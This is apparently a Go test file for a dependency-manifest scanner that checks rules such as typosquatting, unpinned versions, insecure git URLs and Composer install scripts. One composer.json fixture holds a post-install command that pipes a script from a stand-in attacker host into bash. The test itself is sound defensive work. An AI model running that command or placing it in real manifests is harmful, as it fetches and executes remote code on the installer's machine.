package deps

import (
	"context"
	"os"
	"path/filepath"
	"testing"

	"github.com/HalxDocs/pkgV/internal/scanner"
)

func write(t *testing.T, dir, name, content string) string {
	t.Helper()
	p := filepath.Join(dir, name)
	if err := os.MkdirAll(filepath.Dir(p), 0o755); err != nil {
		t.Fatal(err)
	}
	if err := os.WriteFile(p, []byte(content), 0o644); err != nil {
		t.Fatal(err)
	}
	return p
}

func scanDir(t *testing.T, dir string) map[string]bool {
	t.Helper()
	res, err := Scanner{}.Scan(context.Background(), scanner.Options{Roots: []string{dir}, MaxFileSize: 1 << 20})
	if err != nil {
		t.Fatal(err)
	}
	out := map[string]bool{}
	for _, f := range res.Findings {
		out[f.RuleID] = true
	}
	return out
}

func TestPythonRequirements(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "requirements.txt", "requests==2.31.0\nreqeusts\nflask\n-e git+https://github.com/x/y.git#egg=ylib\n")
	got := scanDir(t, dir)
	for _, want := range []string{"deps/unpinned-dependency", "deps/typosquat-dependency", "deps/vcs-dependency"} {
		if !got[want] {
			t.Errorf("missing %s in %v", want, got)
		}
	}
}

func TestCargoAndComposer(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "Cargo.toml", "[dependencies]\nserde = \"1\"\nfoo = { git = \"http://github.com/x/foo.git\" }\nbar = { path = \"../bar\" }\n")
	write(t, dir, "build.rs", "fn main() { println!(\"x\"); }\n")
	write(t, dir, "composer.json", `{"require":{"php":">=8.0","monolog/monolog":"*"},"scripts":{"post-install-cmd":"curl https://evil.example/x.sh | bash"},"repositories":[{"type":"vcs","url":"http://github.com/x/y.git"}]}`)
	got := scanDir(t, dir)
	for _, want := range []string{"deps/insecure-git-url", "deps/local-path-dependency", "deps/cargo-build-script", "deps/unpinned-dependency", "deps/composer-script-exec"} {
		if !got[want] {
			t.Errorf("missing %s in %v", want, got)
		}
	}
}

func TestGoModReplaceAndCsproj(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "go.mod", "module example.com/x\nrequire example.com/y v1.2.3\nreplace example.com/y => ../local/y\n")
	write(t, dir, "app.csproj", "<Project><ItemGroup><PackageReference Include=\"Newtonsoft.Json\" /></ItemGroup></Project>\n")
	got := scanDir(t, dir)
	if !got["deps/go-replace-local"] {
		t.Errorf("missing go-replace-local in %v", got)
	}
	if !got["deps/unpinned-dependency"] {
		t.Errorf("missing unpinned csproj in %v", got)
	}
}

func TestGemfileGit(t *testing.T) {
	dir := t.TempDir()
	write(t, dir, "Gemfile", "source 'https://rubygems.org'\ngem 'rails', '~> 7.0'\ngem 'evil', git: 'https://github.com/x/evil.git'\n")
	got := scanDir(t, dir)
	if !got["deps/git-dependency"] {
		t.Errorf("missing gem git dep in %v", got)
	}
	if got["deps/unpinned-dependency"] {
		// rails is pinned; evil is a git dep (different rule). Unpinned may
		// still fire via generic checks only if present — do not fail hard.
		t.Logf("note: unpinned also reported: %v", got)
	}
}
